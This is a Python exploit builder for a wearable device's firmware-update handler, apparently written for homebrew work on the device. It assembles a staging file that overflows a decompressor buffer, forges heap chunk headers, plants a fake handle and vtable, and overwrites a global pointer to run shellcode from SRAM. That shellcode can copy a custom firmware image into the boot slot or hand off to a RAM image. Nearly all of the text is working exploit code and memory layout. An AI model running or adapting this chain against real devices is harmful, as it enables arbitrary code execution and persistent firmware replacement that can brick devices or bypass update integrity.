#!/usr/bin/env python3
"""Assemble a real `type 0x82` staging file for the overflow chain.

Three layouts are supported.

``--mode slot`` (the original one)
    The overflow is the *first* block and the entry address is sprayed over
    the saved ``lr``.  That only works in the emulator: full boot emulation
    shows the DFU worker stack is below the decompressor buffer, so this mode
    is kept for reference and must not be sent live.

``--mode bss-ram`` (the current chain)
    A real store block comes first, the huge *compressed* block second, and
    the hijack uses the resource-handle pointer, not the stack:

        0x0000  real resource block 0 (store, 0x1009 bytes)
        0x1009  overflow block: 0x4f, len=L, uncompressed=0x1000
                (L covers the whole rest of the file, so the block loop
                 ends exactly at the declared size)
        0x1012  real resource block 1 payload (0xecd bytes)
                ... block-relative filler, at BUF+N:
                +0x1400  out chunk header (kept allocated)
                +0x2408  tail free chunk header (kept free)
                +0x3000  fake NVMS handle, +0x3100 fake vtable
                +0x3200  shellcode (executed from RAM)
                +0x61e0  u32 fake handle -- overwrites *0x2007ad60
        FW_SRC  raw firmware image, FW_LEN bytes, still inside block 1

    The decompressor ignores the declared length for a compressed block and
    stops after 0x1000 output bytes, so the read can be 0x65E10 bytes long.
    ``0x545b8`` reloads ``*0x2007ad60`` after the decompressor returns; the
    fake handle's vtable ``+0xc`` points at the shellcode.  The shellcode is
    position independent and runs from SRAM, so the same artifact works
    whether slot A or slot B is inactive: it recomputes the inactive slot
    from ``Pp`` itself.  The store block means partition 8 sectors 0 and 1
    are rewritten with the official v59 blocks.

    The firmware is inside block 1 rather than appended after it because
    ``0x54d40`` advances by the declared length and returns 1 only when it
    reaches the file size; a trailing image would be parsed as a block and
    produce error 0x56.  It sits above the shellcode/scratch and above
    ``FW_LEN``, so the forward copy to offset 0 never erases unread input.

    This mode needs ``--res-head``: the first two blocks of
    ``PANGU_L_59.res`` (``res_head.bin``, 0x1EDF bytes).

``--mode ram`` (safe first light)
    Same store + overflow stream, but the shellcode does not touch the slot
    or ``Pp``.  It verifies a small self-describing image placed at
    ``0x20060000``, points ``VTOR`` at the image's 32-entry vector table at
    ``0x20060080``, switches the stack to ``0x2007c000`` and jumps to its
    reset vector.  The image is above the heap terminal (``0x20033968``)
    and the CMAC region, so a concurrent ``malloc`` cannot overwrite it.
    A wrong buffer address or a corrupt image ends in ``SYSRESETREQ``; an
    unexpected fault goes to the image's own handler and also resets.  The
    band boots the stock image again.  The only flash writes are the two
    resource blocks the decompressor performs before the hijack (idempotent
    for resource v59).

What `type 0x82` does (verified against 1.0.6.20):

  * `begin` (`0x54630`) opens the **inactive firmware slot** as a scratch
    file, so `D3` writes this staging stream to the slot at file offset 0;
  * `finish` (`0x545b8`) reads that stream back from the slot and writes the
    **decompressed output to NVMS partition 8** (`*0x2007ad60`, "res part"),
    *not* back into the slot.

The slot is therefore left holding the staging stream, which is not a
bootable `Qq` image.  The shellcode copies the raw image from slot offset
``FW_SRC`` down to 0, then patches `Pp`.  `FW_SRC` is above both the stream
and `FW_LEN`, so the forward copy never erases unread input.

Usage:
    python3 stage82.py --mode slot --fw zephyr.fw --slot cached-b \
        --overflow-len 0x77600 --out stage82-b.bin
    python3 stage82.py --mode bss-ram --fw zephyr.fw --out stage-bss.bin
"""

from __future__ import annotations

import argparse
import os
import shutil
import struct
import subprocess
import sys
import tempfile

PAYLOAD = "/tmp/opencode/payload.bin"
CRC_TABLE_OFFSET = 0x194A44
BLOCK_OUT = 0x1000
HEADER = 9
OVERFLOW_LEN = 0x77600

SLOTS = {
    # name: QSPI address of partition offset 0 (cached window, executable)
    "cached-a": 0x16002000,
    "cached-b": 0x16400000,
    "uncached-a": 0x36002000,
    "uncached-b": 0x36400000,
}

# --- .bss hijack / RAM shellcode layout (see poc_bss.py and boot_heap.py) ---
# D5 frees the two 0x2000-byte data buffers *before* queuing validation, so
# the big free chunk starts at their first buffer.  D6's 0x1400 decompressor
# buffer therefore lands at 0x20014f70, not at the old 0x20018f80 (which was
# measured with those buffers still allocated).  The heap trace is in
# AUDIT.md §R.
BSS_BUF = 0x2001_4F70
BSS_RES_PTR = 0x2007_AD60
BSS_OUT_HDR = BSS_BUF + 0x1400
BSS_TAIL_HDR = BSS_BUF + 0x2408
BSS_FAKE_OBJ = BSS_BUF + 0x3000
BSS_FAKE_VT = BSS_BUF + 0x3100
BSS_SHELL = BSS_BUF + 0x3200
BSS_SCRATCH = BSS_BUF + 0x8000
# Keep the read ending at 0x2007ad80, 0x20 bytes past RES_PTR.
BSS_OVERFLOW_LEN = 0x2007_AD80 - BSS_BUF
# After D5 frees both 0x2000 buffers and D6's `out` chunk is carved out, the
# remaining free chunk runs from BSS_TAIL_HDR to the heap terminal.
BSS_TAIL_SIZE = 0x2003_3968 - BSS_TAIL_HDR
RES_STORE_LEN = 0x1009

# --- RAM-only handoff (--mode ram) ---------------------------------------
# The test image sits above the heap terminal (0x20033968) and the CMAC
# region (0x20035400..0x20050c00), so no concurrent malloc can return its
# address; it is still inside the read window, below the stack and below
# the hijacked RES_PTR.  The stack top is above the read window (which ends
# at 0x2007ad80), so the image starts clean.  The top 4 KiB of SRAM
# (0x2007f000..0x2007ffff) is not reserved by the payload; keep the stack
# and marker below it.
RAM_IMG = 0x2006_0000
RAM_STACK = 0x2007_C000
RAM_DELAY = 0x0400_0000       # bounded spin before SYSRESETREQ
RAM_IMG_SRC = "ram_image.S"
RAM_SHELL_SRC = "stage_ram.S"
RAM_RELOC_SHELL_SRC = "stage_ram_reloc.S"

# --- multi-shift ("ram-any") layout --------------------------------------
# The fake handle table covers every 8-byte heap shift d in 0..ANY_DELTA_MAX;
# at d = ANY_DELTA_MAX the read ends exactly at 0x20080000.  The object sits
# at a constant payload offset (so its runtime address is BUF+OBJ_OFF+d), and
# the vtable lives at the fixed absolute address BUF+VT_OFF.  Only the
# vtable entry word is per-shift, at payload offset VT_OFF+0xc-d.
ANY_DELTA_MAX = 0x5280
ANY_STEP = 8
ANY_RES_OFF = BSS_RES_PTR - BSS_BUF          # 0x65DF0
ANY_OBJ_OFF = 0x48000
ANY_VT_OFF = 0x40000
ANY_IMG_OFF = RAM_IMG - BSS_BUF              # 0x4B090

# The stock CMAC image and its CMI queues live at 0x20035400..0x20050bff
# (0x16618-byte image plus the two 0x200-byte rings and the config block).
# The 0x65e10-byte overflow read crosses this whole region, so BLE dies with
# the handoff; the test image and its stack must stay out of it.
CMAC_BASE = 0x2003_5400
CMAC_END = 0x2005_0C00
RAM_TOP_RESERVED = 0x2007_F000


def _tool(name: str) -> str:
    found = shutil.which(name)
    if found:
        return found
    sdk = os.path.expanduser("~/zephyr-sdk-0.17.0/arm-zephyr-eabi/bin")
    candidate = os.path.join(sdk, name)
    if os.path.exists(candidate):
        return candidate
    raise FileNotFoundError(f"{name} not found; install the Zephyr toolchain")


def align_up(value: int, alignment: int) -> int:
    return (value + alignment - 1) & ~(alignment - 1)


def crc_table(payload: bytes) -> list[int]:
    return [struct.unpack_from("<I", payload, CRC_TABLE_OFFSET + 4 * i)[0]
            for i in range(256)]


def crc32(data: bytes, table: list[int]) -> int:
    crc = 0xFFFFFFFF
    for byte in data:
        crc = table[(crc ^ byte) & 0xFF] ^ (crc >> 8)
    return crc ^ 0xFFFFFFFF


def assemble(shell_src: str, fw_src: int, fw_len: int, out_bin: str,
             scratch: int | None = None) -> bytes:
    """Assemble stage.S with FW_SRC/FW_LEN (and optionally SCRATCH) baked in."""
    obj = out_bin + ".o"
    defs = [f"--defsym", f"FW_SRC={fw_src}", f"--defsym", f"FW_LEN={fw_len}"]
    if scratch is not None:
        defs += ["--defsym", f"SCRATCH={scratch}"]
    subprocess.run(
        [_tool("arm-zephyr-eabi-as"), "-mcpu=cortex-m33", "-mthumb",
         *defs, "-o", obj, shell_src],
        check=True,
    )
    subprocess.run(
        [_tool("arm-zephyr-eabi-objcopy"), "-O", "binary", "-j", ".text",
         obj, out_bin],
        check=True,
    )
    return open(out_bin, "rb").read()


def layout(fw_len: int, overflow_len: int) -> tuple[int, int]:
    """Return (FW_SRC, ENTRY_OFFSET) for a given image and overflow length."""
    fw_src = align_up(max(overflow_len, fw_len), BLOCK_OUT)
    entry = align_up(fw_src + fw_len, BLOCK_OUT)
    return fw_src, entry


def build(fw: bytes, shellcode: bytes, entry: int,
          fw_src: int, entry_offset: int, overflow_len: int) -> bytes:
    if len(shellcode) > BLOCK_OUT:
        raise ValueError("shellcode does not fit one 0x1000 block")

    stream = bytearray()

    # Overflow block.  Every word is the shellcode address (Thumb bit set),
    # so wherever the saved lr lands it becomes that address.  The 9-byte
    # header is written last and overwrites the first bytes of the spray.
    spray = entry | 1
    ov = bytearray(overflow_len)
    word = struct.pack("<I", spray)
    for off in range(0, overflow_len, 4):
        end = min(off + 4, overflow_len)
        ov[off:end] = word[:end - off]
    struct.pack_into("<BII", ov, 0, 0x02, overflow_len, BLOCK_OUT)
    stream += ov

    # Pad to the raw image, then the image itself.
    if len(stream) > fw_src:
        raise ValueError("overflow block overlaps FW_SRC")
    stream += b"\xff" * (fw_src - len(stream))
    stream += fw

    # Pad to the entry block, then the shellcode.
    if len(stream) > entry_offset:
        raise ValueError("firmware overlaps the shellcode block")
    stream += b"\xff" * (entry_offset - len(stream))
    block = bytearray(BLOCK_OUT)
    block[:len(shellcode)] = shellcode
    stream += block
    return bytes(stream)


def parse_res_head(res_head: bytes) -> tuple[int, bytes]:
    """Validate the first two resource blocks and return block 1's payload."""
    if len(res_head) < RES_STORE_LEN + HEADER + 1:
        raise ValueError("res_head.bin is too short")
    flags0 = res_head[0]
    csz0, usz0 = struct.unpack_from("<II", res_head, 1)
    if (flags0 & 1) or csz0 != RES_STORE_LEN or usz0 != BLOCK_OUT:
        raise ValueError("res_head.bin does not start with a 0x1009 store block")
    off1 = RES_STORE_LEN
    flags1 = res_head[off1]
    csz1, usz1 = struct.unpack_from("<II", res_head, off1 + 1)
    if not (flags1 & 1) or usz1 != BLOCK_OUT or csz1 > len(res_head) - off1:
        raise ValueError("res_head.bin has no compressed 0x1000 block next")
    return csz1, res_head[off1 + HEADER:off1 + csz1]


def bss_geometry(fw_len: int, overflow_len: int) -> tuple[int, int]:
    """Return (FILE_LEN, FW_SRC) with the image inside the overflow block.

    ``0x54d40`` advances by the *declared* compressed length and only returns
    1 when it reaches the file size.  The image therefore has to be inside
    block 1: block 1's length spans the whole rest of the file.
    """
    total = RES_STORE_LEN + overflow_len
    fw_src = align_up(total - align_up(fw_len, BLOCK_OUT), BLOCK_OUT)
    if fw_src < fw_len:
        raise ValueError("image does not fit inside the overflow block")
    if fw_src < RES_STORE_LEN + 0x9000:
        raise ValueError("image overlaps the shellcode or scratch area")
    if fw_src + fw_len > total:
        raise ValueError("image overlaps the end of the overflow block")
    if BSS_BUF + overflow_len > 0x2008_0000:
        raise ValueError("read would leave SRAM")
    return total, fw_src


def build_bss(fw: bytes, shellcode: bytes, res_head: bytes,
              overflow_len: int) -> tuple[bytes, int]:
    """Build the store + compressed-overflow stream with the RAM shellcode.

    Returns ``(stream, fw_src)``.
    """
    csz1, payload = parse_res_head(res_head)
    total, fw_src = bss_geometry(len(fw), overflow_len)
    if fw_src < RES_STORE_LEN + HEADER + csz1:
        raise ValueError("image overlaps the real compressed payload")
    if not BSS_SHELL - BSS_BUF + len(shellcode) <= BSS_SCRATCH - BSS_BUF:
        raise ValueError("shellcode overlaps the scratch buffer")

    stream = bytearray(total)

    # Block 0: the real resource block, so sector 0 of partition 8 is
    # rewritten with its original contents.
    stream[0:RES_STORE_LEN] = res_head[0:RES_STORE_LEN]

    # Block 1: compressed.  Its declared length spans everything that
    # follows, so the block loop ends exactly at `total`; the decompressor
    # itself stops after 0x1000 output bytes and never looks at the rest.
    off1 = RES_STORE_LEN
    stream[off1] = 0x4F
    struct.pack_into("<II", stream, off1 + 1, overflow_len, BLOCK_OUT)
    stream[off1 + HEADER:off1 + HEADER + len(payload)] = payload

    def at(block_off: int) -> int:
        """File offset of a block-relative (BUF-relative) offset."""
        return off1 + block_off

    # Chunk headers preserved inside the overflow: free(buf) and free(out)
    # must rebuild a consistent list after the decompressor returns.
    struct.pack_into("<I", stream, at(BSS_OUT_HDR - BSS_BUF) + 4, 0x8000_1008)
    struct.pack_into("<II", stream, at(BSS_TAIL_HDR - BSS_BUF),
                     0x2003_3968, BSS_TAIL_SIZE)

    # Fake NVMS handle and vtable; vtable[+0xc] is the program slot.
    struct.pack_into("<I", stream, at(BSS_FAKE_OBJ - BSS_BUF) + 4, BSS_FAKE_VT)
    struct.pack_into("<I", stream, at(BSS_FAKE_VT - BSS_BUF) + 0x0C,
                     BSS_SHELL | 1)

    # Position-independent shellcode, executed straight from SRAM.
    shell_at = at(BSS_SHELL - BSS_BUF)
    stream[shell_at:shell_at + len(shellcode)] = shellcode

    # The global that 0x545b8 reloads after 0x54d40 returns.
    struct.pack_into("<I", stream, at(BSS_RES_PTR - BSS_BUF), BSS_FAKE_OBJ)

    # Raw Qq image.  It is inside block 1 but above the shellcode/scratch and
    # above FW_LEN, so the forward copy to offset 0 is safe.
    stream[fw_src:fw_src + len(fw)] = fw
    return bytes(stream), fw_src


def crc16_ccitt(data: bytes) -> int:
    """CRC-16/CCITT-FALSE: init 0xffff, poly 0x1021, no reflection."""
    crc = 0xFFFF
    for byte in data:
        crc ^= byte << 8
        for _ in range(8):
            crc = ((crc << 1) ^ 0x1021) & 0xFFFF if crc & 0x8000 \
                else (crc << 1) & 0xFFFF
    return crc


def build_ram_image(img_addr: int, stack_top: int,
                    delay: int = RAM_DELAY) -> bytes:
    """Assemble ram_image.S, then patch its length and CRC16 header fields."""
    if not 0 < delay <= 0xFFFF_FFFF:
        raise ValueError("delay must be in 1..0xffffffff")
    tmpdir = tempfile.mkdtemp(prefix="ram_image.", dir="/tmp/opencode")
    obj = os.path.join(tmpdir, "ram_image.o")
    bin_path = os.path.join(tmpdir, "ram_image.bin")
    try:
        subprocess.run(
            [_tool("arm-zephyr-eabi-as"), "-mcpu=cortex-m33", "-mthumb",
             "--defsym", f"IMG_ADDR={img_addr}",
             "--defsym", f"IMG_STACK={stack_top}",
             "--defsym", "IMG_LEN=0x200",
             "--defsym", f"IMG_DELAY={delay}",
             "-o", obj, RAM_IMG_SRC],
            check=True,
        )
        subprocess.run(
            [_tool("arm-zephyr-eabi-objcopy"), "-O", "binary", "-j", ".text",
             obj, bin_path],
            check=True,
        )
        img = bytearray(open(bin_path, "rb").read())
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)
    if len(img) < 0x102 or len(img) > 0x8000:
        raise ValueError(f"test image has unexpected size {len(img)}")
    # The shellcode installs VTOR = image+0x80.  Prove the table is really
    # there and that every fault/IRQ vector points at the +0x40 handler; a
    # header-shaped table would send HardFault through "MIB6"/length instead.
    if struct.unpack_from("<I", img, 0x80)[0] != stack_top:
        raise ValueError("vector table SP does not match RAM_STACK")
    if struct.unpack_from("<I", img, 0x84)[0] != img_addr + 0x101:
        raise ValueError("vector table reset vector is wrong")
    for off in range(0x88, 0x100, 4):
        if struct.unpack_from("<I", img, off)[0] != img_addr + 0x41:
            raise ValueError(f"vector table entry at +0x{off:x} is not "
                             "the fault handler")
    struct.pack_into("<I", img, 0x0C, len(img))
    struct.pack_into("<H", img, 0x10, crc16_ccitt(bytes(img[0x20:])))
    return bytes(img)


def build_ram(shellcode: bytes, img: bytes, res_head: bytes,
              overflow_len: int) -> bytes:
    """Build the store + compressed-overflow stream for the RAM handoff."""
    csz1, payload = parse_res_head(res_head)
    total = RES_STORE_LEN + overflow_len
    if BSS_BUF + overflow_len > 0x2008_0000:
        raise ValueError("read would leave SRAM")
    if HEADER + len(payload) > overflow_len:
        raise ValueError("real compressed payload does not fit in the block")
    need = max(BSS_RES_PTR - BSS_BUF + 4,
               BSS_FAKE_OBJ - BSS_BUF + 8,
               BSS_FAKE_VT - BSS_BUF + 0x10,
               BSS_SHELL - BSS_BUF + len(shellcode))
    if overflow_len < need:
        raise ValueError("overflow does not reach the hijack structures")
    img_off = RAM_IMG - BSS_BUF
    if img_off < 0x9000:
        raise ValueError("test image overlaps the shellcode/scratch area")
    if img_off < HEADER + len(payload):
        raise ValueError("test image overlaps the real compressed payload")
    if img_off + len(img) > overflow_len:
        raise ValueError("test image does not fit inside the read window")
    if img_off + len(img) > BSS_RES_PTR - BSS_BUF:
        raise ValueError("test image overlaps the hijacked pointer")
    if RAM_IMG < CMAC_END and RAM_IMG + len(img) > CMAC_BASE:
        raise ValueError("test image overlaps the CMAC SRAM region")
    if RAM_STACK < BSS_BUF + overflow_len:
        raise ValueError("stack top is inside the overflow read window")
    if RAM_STACK > RAM_TOP_RESERVED:
        raise ValueError("stack top is in the unreserved top 4 KiB")
    if not BSS_SHELL - BSS_BUF + len(shellcode) <= BSS_SCRATCH - BSS_BUF:
        raise ValueError("shellcode overlaps the scratch buffer")

    stream = bytearray(total)
    stream[0:RES_STORE_LEN] = res_head[0:RES_STORE_LEN]

    off1 = RES_STORE_LEN
    stream[off1] = 0x4F
    struct.pack_into("<II", stream, off1 + 1, overflow_len, BLOCK_OUT)
    stream[off1 + HEADER:off1 + HEADER + len(payload)] = payload

    def at(block_off: int) -> int:
        return off1 + block_off

    struct.pack_into("<I", stream, at(BSS_OUT_HDR - BSS_BUF) + 4, 0x8000_1008)
    struct.pack_into("<II", stream, at(BSS_TAIL_HDR - BSS_BUF),
                     0x2003_3968, BSS_TAIL_SIZE)
    struct.pack_into("<I", stream, at(BSS_FAKE_OBJ - BSS_BUF) + 4, BSS_FAKE_VT)
    struct.pack_into("<I", stream, at(BSS_FAKE_VT - BSS_BUF) + 0x0C,
                     BSS_SHELL | 1)

    shell_at = at(BSS_SHELL - BSS_BUF)
    stream[shell_at:shell_at + len(shellcode)] = shellcode

    struct.pack_into("<I", stream, at(BSS_RES_PTR - BSS_BUF), BSS_FAKE_OBJ)

    stream[at(img_off):at(img_off) + len(img)] = img
    return bytes(stream)


def build_ram_any(shellcode: bytes, img: bytes, res_head: bytes,
                  overflow_len: int) -> bytes:
    """Build the shift-tolerant RAM handoff stream.

    Every 8-byte shift d in 0..ANY_DELTA_MAX gets its own fake-handle table
    entry and vtable entry; the object and the image live at constant payload
    offsets and the shellcode relocates the image from IMG_ADDR+d to IMG_ADDR.
    """
    csz1, payload = parse_res_head(res_head)
    total = RES_STORE_LEN + overflow_len
    if overflow_len != BSS_OVERFLOW_LEN:
        raise ValueError("ram-any needs the fixed 0x65E10 read window")
    if BSS_BUF + ANY_DELTA_MAX + overflow_len > 0x2008_0000:
        raise ValueError("largest shift would read past SRAM")
    if HEADER + len(payload) > overflow_len:
        raise ValueError("real compressed payload does not fit in the block")

    shell_off = BSS_SHELL - BSS_BUF
    img_off = ANY_IMG_OFF
    if img_off + len(img) > overflow_len:
        raise ValueError("test image does not fit inside the read window")
    if img_off + len(img) > ANY_RES_OFF:
        raise ValueError("test image overlaps the fake handle table")

    # Ranges that must not share a payload byte.  Everything except the two
    # per-shift word arrays lives at a constant offset.
    ranges = {
        "handle table": (ANY_RES_OFF - ANY_DELTA_MAX, ANY_RES_OFF + 4),
        "vtable array": (ANY_VT_OFF + 0x0C - ANY_DELTA_MAX,
                         ANY_VT_OFF + 0x0C + 4),
        "object": (ANY_OBJ_OFF, ANY_OBJ_OFF + 0x40),
        "shellcode": (shell_off, shell_off + len(shellcode)),
        "image": (img_off, img_off + len(img)),
        "out header": (BSS_OUT_HDR - BSS_BUF, BSS_OUT_HDR - BSS_BUF + 8),
        "tail header": (BSS_TAIL_HDR - BSS_BUF, BSS_TAIL_HDR - BSS_BUF + 8),
        "real payload": (0, len(payload)),
    }
    names = list(ranges)
    for i, a in enumerate(names):
        lo_a, hi_a = ranges[a]
        for b in names[i + 1:]:
            lo_b, hi_b = ranges[b]
            if lo_a < hi_b and lo_b < hi_a:
                raise ValueError(f"{a} overlaps {b}")
    if ANY_VT_OFF + 0x0C - ANY_DELTA_MAX < 0:
        raise ValueError("vtable array would start before the block")
    if ANY_OBJ_OFF < ANY_DELTA_MAX:
        raise ValueError("object would fall below the write window")
    if not BSS_SHELL - BSS_BUF + len(shellcode) <= BSS_SCRATCH - BSS_BUF:
        raise ValueError("shellcode overlaps the scratch buffer")
    if RAM_IMG < CMAC_END and RAM_IMG + ANY_DELTA_MAX + len(img) > CMAC_BASE:
        raise ValueError("test image with the largest shift overlaps CMAC")

    stream = bytearray(total)
    stream[0:RES_STORE_LEN] = res_head[0:RES_STORE_LEN]

    off1 = RES_STORE_LEN
    stream[off1] = 0x4F
    struct.pack_into("<II", stream, off1 + 1, overflow_len, BLOCK_OUT)
    stream[off1 + HEADER:off1 + HEADER + len(payload)] = payload

    def at(block_off: int) -> int:
        return off1 + block_off

    struct.pack_into("<I", stream, at(BSS_OUT_HDR - BSS_BUF) + 4, 0x8000_1008)
    struct.pack_into("<II", stream, at(BSS_TAIL_HDR - BSS_BUF),
                     0x2003_3968, BSS_TAIL_SIZE)

    # Fixed object: +4 is the fixed absolute vtable address.
    struct.pack_into("<I", stream, at(ANY_OBJ_OFF) + 4, BSS_BUF + ANY_VT_OFF)

    # Per-shift handle and vtable entries.
    for d in range(0, ANY_DELTA_MAX + 1, ANY_STEP):
        struct.pack_into("<I", stream, at(ANY_RES_OFF - d),
                         BSS_BUF + ANY_OBJ_OFF + d)
        struct.pack_into("<I", stream, at(ANY_VT_OFF + 0x0C - d),
                         BSS_BUF + shell_off + d + 1)

    shell_at = at(shell_off)
    stream[shell_at:shell_at + len(shellcode)] = shellcode

    stream[at(img_off):at(img_off) + len(img)] = img
    return bytes(stream)


def main(argv: list[str]) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--mode", choices=("slot", "bss-ram", "ram", "ram-any"),
                    default="slot")
    ap.add_argument("--fw", required=False,
                    help="Qq image (slot/bss-ram); not needed for --mode ram")
    ap.add_argument("--shellcode", default=None,
                    help="assembly source; defaults to stage.S or stage_ram.S")
    ap.add_argument("--slot", default="cached-b", choices=sorted(SLOTS))
    ap.add_argument("--overflow-len", type=lambda s: int(s, 0), default=None)
    ap.add_argument("--ram-delay", type=lambda s: int(s, 0), default=RAM_DELAY,
                    help="spin iterations before the RAM test image resets "
                         "(lower only for an offline reset-path test)")
    ap.add_argument("--shell-delay", type=lambda s: int(s, 0), default=0,
                    help="spin iterations at shellcode entry, before any "
                         "validation (live hijack probe; 0 = off)")
    ap.add_argument("--res-head", default="res_head.bin",
                    help="first two blocks of PANGU_L_59.res (bss-ram)")
    ap.add_argument("--payload", default=PAYLOAD)
    ap.add_argument("--out", required=True)
    ap.add_argument("--tmp", default="/tmp/opencode/stage-shell.bin",
                    help="where to write the assembled shellcode")
    args = ap.parse_args(argv[1:])

    payload = open(args.payload, "rb").read()
    table = crc_table(payload)
    if args.mode not in ("ram", "ram-any"):
        if not args.fw:
            ap.error("--fw is required for --mode slot and --mode bss-ram")
        fw = open(args.fw, "rb").read()
    shell_src = args.shellcode or (
        RAM_RELOC_SHELL_SRC if args.mode == "ram-any" else
        RAM_SHELL_SRC if args.mode == "ram" else "stage.S")

    if args.mode in ("ram", "ram-any"):
        overflow_len = args.overflow_len if args.overflow_len is not None \
            else BSS_OVERFLOW_LEN
        res_head = open(args.res_head, "rb").read()
        img = build_ram_image(RAM_IMG, RAM_STACK, args.ram_delay)
        # Assemble the RAM shellcode with the absolute image/stack symbols.
        obj = args.tmp + ".o"
        defs = ["--defsym", f"IMG_ADDR={RAM_IMG}",
                "--defsym", f"IMG_STACK={RAM_STACK}"]
        if args.mode == "ram-any":
            defs += ["--defsym", f"SHELL_BASE={BSS_SHELL}"]
        if args.shell_delay:
            defs += ["--defsym", f"SHELL_DELAY={args.shell_delay}"]
        subprocess.run(
            [_tool("arm-zephyr-eabi-as"), "-mcpu=cortex-m33", "-mthumb",
             *defs, "-o", obj, shell_src],
            check=True,
        )
        subprocess.run(
            [_tool("arm-zephyr-eabi-objcopy"), "-O", "binary", "-j", ".text",
             obj, args.tmp],
            check=True,
        )
        shell = open(args.tmp, "rb").read()
        if args.mode == "ram-any":
            stream = build_ram_any(shell, img, res_head, overflow_len)
        else:
            stream = build_ram(shell, img, res_head, overflow_len)
        entry = BSS_SHELL | 1
        target = f"RAM image at 0x{RAM_IMG:08x} (shift-tolerant, no slot/Pp writes)"
        fw = img
    elif args.mode == "slot":
        overflow_len = args.overflow_len if args.overflow_len is not None \
            else OVERFLOW_LEN
        print("note: --mode slot is the old stack layout; full boot "
              "emulation shows it cannot work on the band. Prefer "
              "--mode bss-ram.", file=sys.stderr)
        slot = SLOTS[args.slot]
        fw_src, entry_offset = layout(len(fw), overflow_len)
        entry = slot + entry_offset
        shell = assemble(shell_src, fw_src, len(fw), args.tmp)
        stream = build(fw, shell, entry, fw_src, entry_offset, overflow_len)
        target = f"slot {args.slot}"
    elif args.mode == "bss-ram":
        overflow_len = args.overflow_len if args.overflow_len is not None \
            else BSS_OVERFLOW_LEN
        res_head = open(args.res_head, "rb").read()
        _, fw_src = bss_geometry(len(fw), overflow_len)
        shell = assemble(shell_src, fw_src, len(fw), args.tmp,
                         scratch=BSS_SCRATCH)
        stream, fw_src = build_bss(fw, shell, res_head, overflow_len)
        entry = BSS_SHELL | 1
        target = "RAM shellcode (slot chosen at runtime)"

    if len(stream) > 0x2FE000:
        print(f"staging file {len(stream)} exceeds the 0x2FE000 slot limit",
              file=sys.stderr)
        return 2
    digest = crc32(stream, table)
    open(args.out, "wb").write(stream)

    print(f"wrote {args.out}: {len(stream)} bytes")
    print(f"target: {target}")
    if args.mode in ("ram", "ram-any"):
        print(f"image: {len(fw)} bytes at 0x{RAM_IMG:08x}, "
              f"stack 0x{RAM_STACK:08x}, delay 0x{args.ram_delay:x}")
        print(f"read window: 0x{BSS_BUF:08x}..0x{BSS_BUF + overflow_len:08x} "
              f"(crosses CMAC 0x{CMAC_BASE:08x}..0x{CMAC_END:08x})")
        print(f"image ends 0x{RAM_IMG + len(fw):08x} outside CMAC "
              f"(0x{CMAC_BASE:08x}..0x{CMAC_END:08x}); "
              f"stack top 0x{RAM_STACK:08x} above the read")
        if args.mode == "ram-any":
            print(f"shift tolerance: 0..0x{ANY_DELTA_MAX:x} "
                  f"(handle table 0x{ANY_RES_OFF - ANY_DELTA_MAX:x}.."
                  f"0x{ANY_RES_OFF:x}, vtable entries 0x"
                  f"{ANY_VT_OFF + 0x0C - ANY_DELTA_MAX:x}.."
                  f"0x{ANY_VT_OFF + 0x0C:x})")
    else:
        print(f"firmware: {len(fw)} bytes at slot offset 0x{fw_src:x}")
    print(f"shellcode: {len(shell)} bytes at "
          + (f"0x{BSS_SHELL:08x}" if args.mode in ("bss-ram", "ram", "ram-any")
             else f"slot offset 0x{entry - SLOTS[args.slot]:x}"))
    print(f"entry: 0x{entry:08x}" + ("" if args.mode in ("bss-ram", "ram",
                                                         "ram-any")
                                      else f" (Thumb 0x{entry | 1:08x})"))
    print(f"overflow block at "
          + ("0x1009" if args.mode in ("bss-ram", "ram", "ram-any") else "0")
          + f", total 0x{overflow_len:x}")
    print("D2 fields: type=0x82 size=0x%x crc=0x%08x mode=0"
          % (len(stream), digest))
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
